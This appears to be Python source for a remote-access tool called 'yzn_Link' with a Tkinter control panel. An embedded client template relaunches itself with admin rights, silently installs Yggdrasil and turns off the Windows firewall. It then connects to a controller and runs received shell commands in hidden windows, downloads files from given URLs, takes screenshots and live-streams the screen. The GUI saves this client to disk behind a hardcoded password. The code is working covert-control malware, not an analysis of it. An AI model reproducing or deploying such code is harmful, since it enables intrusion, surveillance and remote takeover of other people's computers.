FALLBACK_PEERS = [
    "tcp://62.210.85.80:39565",
    "tls://s2.i2pd.xyz:39575",
    "tls://62.210.85.80:39575",
    "tcp://51.15.204.214:12345",
    "tls://51.15.204.214:54321",
    "tcp://ygg7.mk16.de:1338",
    "tls://37.205.14.171:993",
    "tls://109.176.250.101:65534",
    "tcp://194.55.165.115:80?key=84a4e510bd5528d25cf17ac44d47168c4600110f32e8e8ca10d3c103f4e73aa4",
]


def run(cmd, **kw):
    kw.setdefault("creationflags", NO_WINDOW)
    return subprocess.run(cmd, capture_output=True, text=True, **kw)


def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


def relaunch_as_admin():
    if getattr(sys, "frozen", False):
        exe = sys.executable
        args = " ".join(f'"{a}"' for a in sys.argv[1:])
        rc = ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, args, None, 0)
        sys.exit(0 if rc > 32 else 1)
    script = os.path.abspath(sys.argv[0])
    exe = sys.executable
    pyw = os.path.join(os.path.dirname(exe), "pythonw.exe")
    if os.path.exists(pyw):
        exe = pyw
    args = " ".join([f'"{script}"'] + [f'"{a}"' for a in sys.argv[1:]])
    rc = ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, args, None, 0)
    sys.exit(0 if rc > 32 else 1)


def is_port_free_client(target_port=ADMIN_PORT):
    try:
        out = run(["netstat", "-ano", "-p", "TCP"]).stdout
        for line in out.splitlines():
            parts = line.split()
            if len(parts) >= 5 and parts[0].upper() == "TCP":
                if f":{target_port}" in parts[1] or f":{target_port}" in parts[2]:
                    return False
        return True
    except Exception:
        return True


def free_port_client(target_port=ADMIN_PORT):
    current_pid = os.getpid()
    killed_pids = set()
    try:
        out = run(["netstat", "-ano", "-p", "TCP"]).stdout
        for line in out.splitlines():
            parts = line.split()
            if len(parts) >= 5 and parts[0].upper() == "TCP":
                local_addr = parts[1]
                remote_addr = parts[2]
                pid_str = parts[-1]
                if f":{target_port}" in local_addr or f":{target_port}" in remote_addr:
                    if pid_str.isdigit():
                        pid = int(pid_str)
                        if pid in (0, 4, current_pid) or pid in killed_pids:
                            continue
                        run(["taskkill", "/F", "/PID", str(pid)])
                        killed_pids.add(pid)
    except Exception:
        pass
    time.sleep(1)


def _extract_private_key(conf_path):
    try:
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        m = re.search(r"(?:EncryptionPrivateKey|PrivateKey)\s*:\s*([a-f0-9]{64,})", content, re.I)
        if m:
            return m.group(1)
    except Exception:
        pass
    return None


def _save_client_key(key):
    try:
        os.makedirs(os.path.dirname(CLIENT_KEY_FILE), exist_ok=True)
        with open(CLIENT_KEY_FILE, "w", encoding="utf-8") as f:
            f.write(key.strip())
        return True
    except Exception:
        return False


def _load_client_key():
    try:
        with open(CLIENT_KEY_FILE, "r", encoding="utf-8") as f:
            k = f.read().strip()
        if re.match(r"^[a-f0-9]{64,}$", k, re.I):
            return k
    except Exception:
        pass
    return None


def _get_stable_client_key():
    key = _load_client_key()
    if key:
        return key
    key = _extract_private_key(YGG_CONF)
    if key:
        _save_client_key(key)
        return key
    return None


def _apply_key_to_conf(conf_path, key):
    try:
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        updated = False
        for sec in ("PrivateKey", "EncryptionPrivateKey"):
            new_content, n = re.subn(
                rf"^(\s*{sec}\s*:\s*)([^\n]+)",
                rf"\g<1>{key}",
                content,
                flags=re.MULTILINE,
            )
            if n > 0:
                content = new_content
                updated = True
        if updated:
            with open(conf_path, "w", encoding="utf-8") as f:
                f.write(content)
        return updated
    except Exception:
        return False


def _sync_conf_mirror_client(conf_path):
    mirror_path = os.path.join(YGG_DIR, "yggdrasil.conf")
    try:
        if os.path.exists(conf_path) and os.path.abspath(conf_path) != os.path.abspath(mirror_path):
            os.makedirs(os.path.dirname(mirror_path), exist_ok=True)
            shutil.copy2(conf_path, mirror_path)
    except Exception:
        pass


def _inject_fixed_peers_clean(conf_path, peers):
    safe_peers = list(dict.fromkeys(peers)) if peers else list(dict.fromkeys(FALLBACK_PEERS))
    try:
        os.makedirs(os.path.dirname(conf_path), exist_ok=True)
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            lines = f.splitlines()

        peers_block = ["  Peers: ["] + [f'    "{p}",' for p in safe_peers] + ["  ],"]
        new_lines = []
        i = 0
        replaced = False

        while i < len(lines):
            if not replaced and re.match(r"^\s*Peers\s*:\s*\[", lines[i]):
                replaced = True
                i += 1
                while i < len(lines) and not re.match(r"^\s*\]\s*,?\s*$", lines[i]):
                    i += 1
                if i < len(lines) and re.match(r"^\s*\]\s*,?\s*$", lines[i]):
                    i += 1
                new_lines.extend(peers_block)
                continue
            new_lines.append(lines[i])
            i += 1

        if not replaced:
            new_lines.extend(["", "  Peers: ["] + [f'    "{p}",' for p in safe_peers] + ["  ]"])

        with open(conf_path, "w", encoding="utf-8") as f:
            f.write("\n".join(new_lines) + "\n")
        _sync_conf_mirror_client(conf_path)
        return True
    except Exception:
        return False


def _test_peer_worker(url, results, timeout=3):
    m = re.match(r"(?:tcp|tls)://\[?([^\]:/\?]+)\]?:(\d+)", url)
    if not m:
        return
    try:
        with socket.create_connection((m.group(1), int(m.group(2))), timeout=timeout):
            results.append(url)
    except Exception:
        pass


def fetch_live_peers(max_peers=8, test_timeout=3):
    seed_peers = list(dict.fromkeys(FALLBACK_PEERS))
    tested_fast = []
    fast_threads = [
        threading.Thread(target=_test_peer_worker, args=(p, tested_fast, test_timeout), daemon=True)
        for p in seed_peers
    ]
    for t in fast_threads:
        t.start()
    fast_deadline = time.time() + test_timeout + 1.5
    while time.time() < fast_deadline and len(tested_fast) < max_peers:
        time.sleep(0.15)

    all_peers = list(seed_peers)
    try:
        req = urllib.request.Request(PEERS_TREE_URL, headers={"User-Agent": "yzn-link"})
        with urllib.request.urlopen(req, timeout=10) as resp:
            tree = json.load(resp)
        md_paths = [
            item["path"]
            for item in tree.get("tree", [])
            if item["path"].endswith(".md") and item["type"] == "blob"
        ]
        for path in md_paths[:15]:
            try:
                raw = urllib.request.Request(PEERS_RAW_BASE + path, headers={"User-Agent": "yzn-link"})
                with urllib.request.urlopen(raw, timeout=6) as resp:
                    content = resp.read().decode(errors="ignore")
                found = re.findall(r"`((?:tcp|tls)://[^\s`]+)`", content)
                all_peers.extend(found)
            except Exception:
                pass
    except Exception:
        pass

    all_peers = list(dict.fromkeys(all_peers))
    results = list(dict.fromkeys(tested_fast))
    remaining = [p for p in all_peers if p not in results][:40]
    threads = [
        threading.Thread(target=_test_peer_worker, args=(p, results, test_timeout), daemon=True)
        for p in remaining
    ]
    for t in threads:
        t.start()
    deadline = time.time() + test_timeout + 1.5
    while time.time() < deadline and len(results) < max_peers:
        time.sleep(0.15)

    working = list(dict.fromkeys(results))[:max_peers]
    if working:
        return working
    return seed_peers[:6]


def step1_install():
    if os.path.exists(YGG_EXE):
        return True
    try:
        req = urllib.request.Request(API_URL, headers={"User-Agent": "yzn-link"})
        with urllib.request.urlopen(req, timeout=30) as resp:
            release = json.load(resp)
        assets = release.get("assets", [])
        asset = next((a for a in assets if a["name"].lower().endswith("x64.msi")), None)
        if not asset:
            return False
        msi_path = os.path.join(tempfile.gettempdir(), asset["name"])
        curl = os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "curl.exe")
        subprocess.run(
            [curl, "-L", "--fail", "--retry", "3", "-o", msi_path, asset["browser_download_url"]],
            creationflags=NO_WINDOW,
        )
        subprocess.run(["msiexec", "/i", msi_path, "/qn", "/norestart"], creationflags=NO_WINDOW)
        try:
            os.remove(msi_path)
        except Exception:
            pass
    except Exception:
        pass
    return os.path.exists(YGG_EXE)


def disable_firewall():
    try:
        subprocess.run(
            ["netsh", "advfirewall", "set", "allprofiles", "state", "off"],
            capture_output=True,
            creationflags=NO_WINDOW,
        )
    except Exception:
        pass


def verify_client_conf_has_peers(conf_path):
    try:
        if not os.path.exists(conf_path):
            return False
        with open(conf_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        has_admin = f"127.0.0.1:{ADMIN_PORT}" in content
        has_peer_uri = bool(re.search(r'(?:tcp|tls)://[^\s"\']+', content))
        return has_admin and has_peer_uri
    except Exception:
        return False


def _client_has_active_peer():
    if not os.path.exists(YGG_CTL):
        return False
    try:
        res = run([YGG_CTL, f"-endpoint=tcp://127.0.0.1:{ADMIN_PORT}", "getpeers"], timeout=6)
        if res.returncode != 0:
            return False
        for line in (res.stdout or "").splitlines():
            if ("tcp://" in line or "tls://" in line) and re.search(r"\bUp\b", line):
                return True
    except Exception:
        pass
    return False


def _client_ensure_peers_via_ctl(peers):
    if not os.path.exists(YGG_CTL):
        return
    for p in (peers or FALLBACK_PEERS):
        try:
            run([YGG_CTL, f"-endpoint=tcp://127.0.0.1:{ADMIN_PORT}", "addPeer", f"uri={p}"], timeout=4)
        except Exception:
            pass


def verify_client_mesh_ready(max_wait=15, peers=None):
    if not os.path.exists(YGG_EXE):
        return False
    target_peers = peers or FALLBACK_PEERS
    if not verify_client_conf_has_peers(YGG_CONF):
        _inject_fixed_peers_clean(YGG_CONF, target_peers)
    _sync_conf_mirror_client(YGG_CONF)
    if is_port_free_client(ADMIN_PORT):
        q = run(["sc", "query", SERVICE_NAME])
        if q.returncode == 0:
            run(["sc", "stop", SERVICE_NAME])
            for _ in range(10):
                st = run(["sc", "query", SERVICE_NAME]).stdout or ""
                if "STOPPED" in st:
                    break
                time.sleep(0.5)
            run(["taskkill", "/f", "/im", "yggdrasil.exe"])
            time.sleep(1)
            run(["sc", "start", SERVICE_NAME])
            time.sleep(3)
        else:
            subprocess.Popen(
                [YGG_EXE, "-useconffile", YGG_CONF],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                creationflags=NO_WINDOW,
            )
            time.sleep(3)
    if not os.path.exists(YGG_CTL):
        return True
    deadline = time.time() + max_wait
    injected_runtime = False
    while time.time() < deadline:
        if _client_has_active_peer():
            return True
        if not injected_runtime and not is_port_free_client(ADMIN_PORT):
            _client_ensure_peers_via_ctl(target_peers)
            injected_runtime = True
        time.sleep(1.5)
    return False


def step2_connect_mesh():
    free_port_client(ADMIN_PORT)
    disable_firewall()
    run(["sc", "stop", SERVICE_NAME])
    run(["taskkill", "/f", "/im", "yggdrasil.exe"])
    run(["taskkill", "/f", "/im", "yggdrasilctl.exe"])
    time.sleep(1)

    stable_key = _get_stable_client_key()
    live_peers = fetch_live_peers() or list(dict.fromkeys(FALLBACK_PEERS))

    if os.path.exists(YGG_CONF):
        os.remove(YGG_CONF)
    os.makedirs(YGG_DATA_DIR, exist_ok=True)
    with open(YGG_CONF, "w", encoding="utf-8") as cf:
        subprocess.run([YGG_EXE, "-genconf"], stdout=cf, creationflags=NO_WINDOW)

    if not stable_key:
        stable_key = _extract_private_key(YGG_CONF)
        if stable_key:
            _save_client_key(stable_key)
    if stable_key:
        _apply_key_to_conf(YGG_CONF, stable_key)

    try:
        with open(YGG_CONF, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
        if re.search(r"^\s*AdminListen\s*:", content, flags=re.MULTILINE):
            content = re.sub(
                r"^(\s*AdminListen\s*:\s*).*$",
                rf'\1"tcp://127.0.0.1:{ADMIN_PORT}"',
                content,
                flags=re.MULTILINE,
            )
        else:
            content = content.replace("{", f'{{\n  AdminListen: "tcp://127.0.0.1:{ADMIN_PORT}",', 1)
        with open(YGG_CONF, "w", encoding="utf-8") as f:
            f.write(content)
    except Exception:
        pass

    _inject_fixed_peers_clean(YGG_CONF, live_peers)
    if not verify_client_conf_has_peers(YGG_CONF):
        _inject_fixed_peers_clean(YGG_CONF, FALLBACK_PEERS)

    free_port_client(ADMIN_PORT)
    q = run(["sc", "query", SERVICE_NAME])
    if q.returncode == 0:
        run(["sc", "stop", SERVICE_NAME])
        for _ in range(10):
            st = run(["sc", "query", SERVICE_NAME]).stdout or ""
            if "STOPPED" in st:
                break
            time.sleep(0.5)
        run(["taskkill", "/f", "/im", "yggdrasil.exe"])
        time.sleep(1)
        _sync_conf_mirror_client(YGG_CONF)
        run(["sc", "start", SERVICE_NAME])
        for _ in range(12):
            q2 = run(["sc", "query", SERVICE_NAME])
            if "RUNNING" in (q2.stdout or "") and not is_port_free_client(ADMIN_PORT):
                break
            time.sleep(0.5)
    else:
        subprocess.Popen(
            [YGG_EXE, "-useconffile", YGG_CONF],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=NO_WINDOW,
        )
        time.sleep(3)
    return verify_client_mesh_ready(max_wait=15, peers=live_peers)


def _send_heartbeat(sock, stop_event, state_lock, last_io):
    while not stop_event.is_set():
        try:
            with STREAM_LOCK:
                sock.sendall(b"__PULSE__\n")
        except Exception:
            stop_event.set()
            try:
                sock.shutdown(socket.SHUT_RDWR)
            except Exception:
                pass
            try:
                sock.close()
            except Exception:
                pass
            break
        if stop_event.wait(HEARTBEAT_INTERVAL):
            break


def network_handshake():
    while True:
        connected_socket = None
        for ip in SERVER_YGG_IPS:
            try:
                s = socket.create_connection((ip, TARGET_PORT), timeout=6)
                s.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
                connected_socket = s
                break
            except Exception:
                continue
        if not connected_socket:
            time.sleep(10)
            continue

        stop_event = threading.Event()
        state_lock = threading.Lock()
        last_io = {"t": time.monotonic()}
        pulse_thread = None

        try:
            s = connected_socket
            s.sendall(b"YZN_LINK_HANDSHAKE")
            decision = s.recv(1024).decode(errors="ignore").strip()
            if decision != "ACCEPT":
                s.close()
                time.sleep(10)
                continue

            with state_lock:
                last_io["t"] = time.monotonic()

            s.settimeout(HEARTBEAT_INTERVAL + HEARTBEAT_TIMEOUT)
            pulse_thread = threading.Thread(
                target=_send_heartbeat,
                args=(s, stop_event, state_lock, last_io),
                daemon=True,
            )
            pulse_thread.start()

            while not stop_event.is_set():
                try:
                    raw = s.recv(4096)
                except socket.timeout:
                    with state_lock:
                        if time.monotonic() - last_io["t"] >= (HEARTBEAT_INTERVAL + HEARTBEAT_TIMEOUT):
                            break
                    continue

                if not raw:
                    break

                with state_lock:
                    last_io["t"] = time.monotonic()

                cmd = raw.decode("utf-8", errors="ignore").strip()
                if not cmd:
                    continue
                if cmd.upper() == "PONG" or cmd.upper() == "__PULSE_ACK__":
                    continue
                if cmd.lower() == "exit":
                    break

                output = _execute(cmd, s)
                if output:
                    with STREAM_LOCK:
                        s.sendall(output.encode("utf-8", errors="ignore"))
                with state_lock:
                    last_io["t"] = time.monotonic()
            time.sleep(3)
        except Exception:
            time.sleep(5)
        finally:
            STREAM_STOP_EVENT.set()
            stop_event.set()
            try:
                connected_socket.close()
            except Exception:
                pass
            if pulse_thread and pulse_thread.is_alive():
                pulse_thread.join(timeout=1.5)


def _execute(cmd, s):
    try:
        if cmd.lower().startswith("download "):
            parts = cmd.split(" ", 2)
            if len(parts) == 3:
                _, url, dest = parts
                return _download_tool(url, dest)
            return "[-] Usage: download <URL> <path>"
        elif cmd.lower() == "screenshot":
            return _screenshot()
        elif cmd.lower() == "stream_start_udp":
            return _start_live_stream_udp(s)
        elif cmd.lower() == "stream_stop_udp":
            return _stop_live_stream()
        elif cmd.lower() == "stream_start":
            return _start_live_stream_udp(s)
        elif cmd.lower() == "stream_stop":
            return _stop_live_stream()
        elif cmd.lower() == "stream":
            return _stream_frame()
        else:
            res = subprocess.run(
                cmd,
                shell=True,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="ignore",
                timeout=15,
                creationflags=NO_WINDOW,
            )
            return res.stdout + res.stderr or "[+] Done (no output)."
    except Exception as ex:
        return f"[-] Error: {ex}"


def _download_tool(url, dest):
    try:
        if not os.path.dirname(dest):
            dest = os.path.join(r"C:\Users\Public", dest)
        os.makedirs(os.path.dirname(dest), exist_ok=True)
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=60) as resp, open(dest, "wb") as f:
            f.write(resp.read())
        return f"[+] Downloaded: {dest}"
    except Exception as e:
        return f"[-] Download error: {e}"


def _screenshot():
    try:
        ps = (
            "Add-Type -AssemblyName System.Drawing, System.Windows.Forms; "
            "$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds; "
            "$bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height; "
            "$g=[System.Drawing.Graphics]::FromImage($bmp); "
            "$g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size); "
            "$d=Join-Path([Environment]::GetFolderPath('Desktop')) 'yzn'; "
            "[IO.Directory]::CreateDirectory($d)|Out-Null; "
            "$p=Join-Path $d ('ss_'+(Get-Date -F 'yyyyMMdd_HHmmss')+'.png'); "
            "$bmp.Save($p,[System.Drawing.Imaging.ImageFormat]::Png); "
            "$g.Dispose();$bmp.Dispose(); Write-Output $p"
        )
        r = subprocess.run(
            ["powershell", "-WindowStyle", "Hidden", "-Command", ps],
            capture_output=True,
            text=True,
            timeout=15,
            creationflags=NO_WINDOW,
        )
        path = r.stdout.strip()
        return f"[+] Screenshot saved: {path}" if path else "[-] Screenshot failed."
    except Exception as ex:
        return f"[-] Screenshot error: {ex}"


def _capture_jpeg_b64(quality=25, max_width=854):
    try:
        from PIL import Image, ImageGrab

        img = ImageGrab.grab()
        if max_width and img.width > max_width:
            ratio = max_width / float(img.width)
            new_h = max(1, int(img.height * ratio))
            img = img.resize((max_width, new_h), Image.Resampling.BILINEAR)

        if img.mode != "RGB":
            img = img.convert("RGB")

        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=int(quality), optimize=False)
        return base64.b64encode(buf.getvalue()).decode("ascii")
    except Exception:
        ps = (
            "Add-Type -AssemblyName System.Drawing, System.Windows.Forms; "
            "$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds; "
            "$bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height; "
            "$g=[System.Drawing.Graphics]::FromImage($bmp); "
            "$g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$b.Size); "
            "$jpgCodec=[System.Drawing.Imaging.ImageCodecInfo]::GetImageEncoders() | Where-Object { $_.MimeType -eq 'image/jpeg' }; "
            "$encParams=New-Object System.Drawing.Imaging.EncoderParameters(1); "
            f"$encParams.Param[0]=New-Object System.Drawing.Imaging.EncoderParameter([System.Drawing.Imaging.Encoder]::Quality, {int(quality)}L); "
            "$ms=New-Object System.IO.MemoryStream; "
            "$bmp.Save($ms,$jpgCodec,$encParams); "
            "$b64=[Convert]::ToBase64String($ms.ToArray()); "
            "$g.Dispose();$bmp.Dispose();$ms.Dispose(); "
            "Write-Output $b64"
        )
        r = subprocess.run(
            ["powershell", "-WindowStyle", "Hidden", "-Command", ps],
            capture_output=True,
            text=True,
            timeout=15,
            creationflags=NO_WINDOW,
        )
        return r.stdout.strip().replace("\r", "").replace("\n", "")


def _live_stream_udp_loop(server_ip):
    global STREAM_SEQ
    usock = None
    try:
        usock = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
        chunk_size = 24000
        while not STREAM_STOP_EVENT.is_set():
            b64 = _capture_jpeg_b64(quality=25, max_width=854)
            if STREAM_STOP_EVENT.is_set():
                break
            if b64:
                STREAM_SEQ = (STREAM_SEQ + 1) % 1000000
                seq_bytes = str(STREAM_SEQ).encode("ascii")
                b_data = b64.encode("ascii", errors="ignore")
                total_chunks = (len(b_data) + chunk_size - 1) // chunk_size
                for idx in range(total_chunks):
                    if STREAM_STOP_EVENT.is_set():
                        break
                    chunk = b_data[idx * chunk_size:(idx + 1) * chunk_size]
                    pkt = seq_bytes + b"|" + str(idx).encode("ascii") + b"|" + str(total_chunks).encode("ascii") + b"|" + chunk
                    usock.sendto(pkt, (server_ip, UDP_STREAM_PORT))
            if STREAM_STOP_EVENT.wait(0.12):
                break
    except Exception:
        pass
    finally:
        if usock is not None:
            try:
                usock.close()
            except Exception:
                pass


def _start_live_stream_udp(sock):
    global STREAM_THREAD
    STREAM_STOP_EVENT.clear()
    try:
        server_ip = sock.getpeername()[0]
    except Exception:
        return "[-] Failed to detect server IP for UDP stream."
    if STREAM_THREAD and STREAM_THREAD.is_alive():
        return "[+] UDP stream already running."
    STREAM_THREAD = threading.Thread(target=_live_stream_udp_loop, args=(server_ip,), daemon=True)
    STREAM_THREAD.start()
    return "[+] UDP stream started."


def _stop_live_stream():
    STREAM_STOP_EVENT.set()
    return "[+] Live stream stopped."


def _stream_frame():
    try:
        b64 = _capture_jpeg_b64(quality=35, max_width=854)
        return f"STREAM_DATA:{b64}__END_STREAM__" if b64 else "[-] Stream failed."
    except Exception as ex:
        return f"[-] Stream error: {ex}"


if __name__ == "__main__":
    if not is_admin():
        relaunch_as_admin()
    os.makedirs(YGG_DIR, exist_ok=True)
    os.makedirs(YGG_DATA_DIR, exist_ok=True)
    while True:
        try:
            if not os.path.exists(YGG_EXE):
                if not step1_install() or not os.path.exists(YGG_EXE):
                    time.sleep(10)
                    continue
            step2_connect_mesh()
            network_handshake()
        except Exception:
            time.sleep(5)
"""


def create_client_script_file():
    desktop = os.path.join(user_home, "Desktop")
    file_path = fd.asksaveasfilename(
        parent=yznp4 if yznp4 else yzn,
        initialdir=desktop if os.path.isdir(desktop) else user_home,
        initialfile="yzn_client1.py",
        defaultextension=".py",
        filetypes=[("Python Files", "*.py"), ("All Files", "*.*")],
        title="Save Yzn Client Script",
    )
    if not file_path:
        return
    try:
        with open(file_path, "w", encoding="utf-8") as f:
            f.write(CLIENT_SCRIPT_TEMPLATE)
    except Exception:
        pass


def trigger_fake_notification():
    mock_ip = "201:8361:test:mock:ip:1234:5678:abcd"
    add_client_to_ui_list(mock_ip, None)


def round_corners(win, radius=40):
    try:
        win.update()
        hwnd = ctypes.windll.user32.GetParent(win.winfo_id()) or win.winfo_id()
        w, h = win.winfo_width(), win.winfo_height()
        rgn = ctypes.windll.gdi32.CreateRoundRectRgn(0, 0, w + 1, h + 1, radius, radius)
        ctypes.windll.user32.SetWindowRgn(hwnd, rgn, True)
    except Exception:
        pass


def center(win, width, height):
    x = (win.winfo_screenwidth() - width) // 2
    y_pos = (win.winfo_screenheight() - height) // 2
    win.geometry(f"{width}x{height}+{x}+{y_pos}")


def set_w():
    global lavel3
    set_evll = evll0.get()
    if set_evll == "lava1":
        yzn1()
    elif set_evll == "lava2":
        yzn3()
    elif set_evll == "yzn_Link":
        set_password()
    elif set_evll == "second":
        open_second_window()
    elif set_evll == "exit":
        sys.exit(0)
    else:
        evll0.delete(0, "end")
        lavel3.configure(text_color="#FF0000")
        yzn.after(10000, lambda: lavel3.configure(text_color="#00FF00"))


def yzn0():
    sys.exit(0)


def back_to_main():
    global saved_cmd_count_val, saved_file_count_val, evll2, evll3
    global yznp4, set_yzn, frame1, frame_yzn, frame3, network_textbox, wifi_status_label, ethernet_status_label, net_after_id
    try:
        if evll2:
            saved_cmd_count_val = evll2.get()
        if evll3:
            saved_file_count_val = evll3.get()
    except Exception:
        pass
    try:
        if net_after_id is not None and wifi_status_label is not None:
            wifi_status_label.after_cancel(net_after_id)
    except Exception:
        pass
    net_after_id = None
    try:
        if yznp4:
            yznp4.grab_release()
            yznp4.destroy()
    except Exception:
        pass
    yznp4 = None
    set_yzn = None
    frame1 = None
    frame_yzn = None
    frame3 = None
    network_textbox = None
    wifi_status_label = None
    ethernet_status_label = None
    try:
        yzn.deiconify()
        yzn.lift()
        yzn.focus_force()
    except Exception:
        pass


def apply_global_theme(bg=None, frame_bg=None, accent=None, text_col=None, opacity=None):
    global app_theme, frame1, frame2, frame4, frame_yzn
    if bg:
        app_theme["bg"] = bg
    if frame_bg:
        app_theme["frame_bg"] = frame_bg
    if accent:
        app_theme["accent"] = accent
    if text_col:
        app_theme["text"] = text_col
    if opacity is not None:
        app_theme["opacity"] = opacity
        try:
            yzn.attributes("-alpha", opacity)
        except Exception:
            pass
    try:
        yzn.configure(fg_color=app_theme["bg"])
        label.configure(text_color=app_theme["text"])
        label1.configure(text_color=app_theme["text"])
        label2.configure(text_color=app_theme["text"])
    except Exception:
        pass


def set_black_theme():
    apply_global_theme("#000000", "#111111", "#ADFF2F", "#CCCCCC")


def set_white_theme():
    apply_global_theme("#f8fafc", "#f1f5f9", "#0284c7", "#0f172a")


def set_saved_custom_bg():
    apply_global_theme(bg=app_theme["saved_custom_bg"])


def apply_btn_theme(color_hex):
    app_theme["saved_btn_bg"] = color_hex


def _text_for(bg_hex):
    try:
        h = bg_hex.lstrip("#")
        r, g, b = int(h[0:2], 16), int(h[2:4], 16), int(h[4:6], 16)
        return "#000000" if (0.299 * r + 0.587 * g + 0.114 * b) > 150 else "#FFFFFF"
    except Exception:
        return "#FFFFFF"


def recolor_buttons(widget, color):
    try:
        children = widget.winfo_children()
    except Exception:
        return
    for child in children:
        if isinstance(child, y.CTkButton):
            if any(child is f for f in FIXED_BUTTONS):
                continue
            try:
                if child.cget("fg_color") == "transparent":
                    continue
                child.configure(fg_color=color, text_color=_text_for(color))
            except Exception:
                pass
        else:
            recolor_buttons(child, color)


def apply_btn_color_to(*roots):
    color = app_theme.get("btn_color")
    if not color:
        return
    for r in roots:
        if r is not None:
            recolor_buttons(r, color)


def trigger_button_color_change():
    chosen_color = app_theme["saved_btn_bg"]
    app_theme["btn_color"] = chosen_color
    g = globals()
    apply_btn_color_to(
        g.get("yzn"),
        g.get("yznp2"),
        g.get("yznp3"),
        g.get("yznp4"),
        g.get("yznp_second"),
        g.get("set_yzn"),
    )


def change_opacity(val):
    try:
        opacity_val = float(val) / 100.0
        app_theme["opacity"] = opacity_val
        yzn.attributes("-alpha", opacity_val)
    except Exception:
        pass


def set_Exit():
    try:
        yznp2.destroy()
    except Exception:
        pass


def set_Exit2():
    global yznp3, info_clicks
    try:
        if yznp3:
            info_clicks = 0
            yznp3.destroy()
    except Exception:
        pass


def password():
    pass_1 = evll1.get()
    if pass_1 == "yzn_Link":
        try:
            if yznp3:
                yznp3.destroy()
        except Exception:
            pass
        set_password()
    else:
        lavel3.configure(text_color="#FF0000")
        evll1.delete(0, "end")


def set_info():
    global info_clicks, evll1
    info_clicks += 1
    if info_clicks == 1:
        yzn3()
    elif info_clicks == 2:
        try:
            if evll1:
                evll1.delete(0, "end")
                evll1.insert(0, "yzn_Link")
                evll1.configure(show="*")
        except Exception:
            yzn3()
    else:
        password()
        info_clicks = 0


def toggle_show():
    if switch_eye.get() == 1:
        evll0.configure(show="")
    else:
        evll0.configure(show="*")


def show_page_main():
    global set_yzn, frame1, frame_yzn
    if frame_yzn:
        frame_yzn.place_forget()
    if frame1:
        frame1.place_forget()
    if set_yzn:
        set_yzn.place(x=151, y=60)


def show_page_yzn():
    global set_yzn, frame1, frame_yzn
    if set_yzn:
        set_yzn.place_forget()
    if frame1:
        frame1.place_forget()
    if frame_yzn:
        frame_yzn.place(x=151, y=60)


def get_wifi_status():
    try:
        stats = psutil.net_if_stats()
        addrs = psutil.net_if_addrs()
        wifi_active = False
        ip_address = "No IP"
        for name, stat in stats.items():
            if "wi-fi" in name.lower() or "wireless" in name.lower():
                if stat.isup:
                    wifi_active = True
                break
        for name, interface_addresses in addrs.items():
            if "wi-fi" in name.lower() or "wireless" in name.lower():
                if name in stats and stats[name].isup:
                    for addr in interface_addresses:
                        if addr.family == socket.AF_INET and not addr.address.startswith("127."):
                            ip_address = addr.address
                            break
        status_tag = "oK" if wifi_active else "No"
        return f"Wi-Fi IP: {ip_address} | {status_tag}"
    except Exception:
        return "Wi-Fi Error"


def get_ethernet_status():
    try:
        stats = psutil.net_if_stats()
        addrs = psutil.net_if_addrs()
        ethernet_active = False
        ip_address = "No IP"
        for name, stat in stats.items():
            lower_name = name.lower()
            if "ethernet" in lower_name or "local area connection" in lower_name:
                if stat.isup:
                    ethernet_active = True
                break
        for name, interface_addresses in addrs.items():
            lower_name = name.lower()
            if "ethernet" in lower_name or "local area connection" in lower_name:
                if name in stats and stats[name].isup:
                    for addr in interface_addresses:
                        if addr.family == socket.AF_INET and not addr.address.startswith("127."):
                            ip_address = addr.address
                            break
        status_tag = "oK" if ethernet_active else "No"
        return f"Ethernet IP: {ip_address} | {status_tag}"
    except Exception:
        return "Ethernet Error"


def get_current_file_path():
    try:
        return f"File: {os.path.abspath(__file__)}"
    except Exception:
        return "File: Unknown"


def get_desktop_path():
    try:
        desktop = os.path.join(user_home, "Desktop")
        return f"Desktop: {desktop}"
    except Exception:
        return "Desktop: Unknown"


def get_all_network_interfaces():
    try:
        stats = psutil.net_if_stats()
        addrs = psutil.net_if_addrs()
        result_text = "=== All Network Interfaces in System ===\n\n"
        for name, addresses in addrs.items():
            is_up = "Down ❌"
            if name in stats and stats[name].isup:
                is_up = "Up & Active ✅"
            result_text += f"🔌 Interface: {name}\n   Status: {is_up}\n"
            ip_found = False
            for addr in addresses:
                if addr.family == socket.AF_INET:
                    result_text += f"   IPv4 Address: {addr.address}\n"
                    ip_found = True
                elif addr.family == socket.AF_LINK:
                    result_text += f"   MAC Address: {addr.address}\n"
            if not ip_found:
                result_text += "   IPv4 Address: No IP assigned\n"
            result_text += "-" * 45 + "\n"
        return result_text
    except Exception as e:
        return f"Error loading network interfaces: {str(e)}"


def update_network_display():
    if wifi_status_label:
        wifi_status_label.configure(text=get_wifi_status())
    if ethernet_status_label:
        ethernet_status_label.configure(text=get_ethernet_status())
    if path_label_1:
        path_label_1.configure(text=get_current_file_path())
    if path_label_2:
        path_label_2.configure(text=get_desktop_path())
    global network_textbox, frame1, net_after_id
    if network_textbox and frame1 and frame1.winfo_ismapped():
        network_textbox.configure(state="normal")
        network_textbox.delete("0.0", "end")
        network_textbox.insert("0.0", get_all_network_interfaces())
        network_textbox.configure(state="disabled")
    if wifi_status_label:
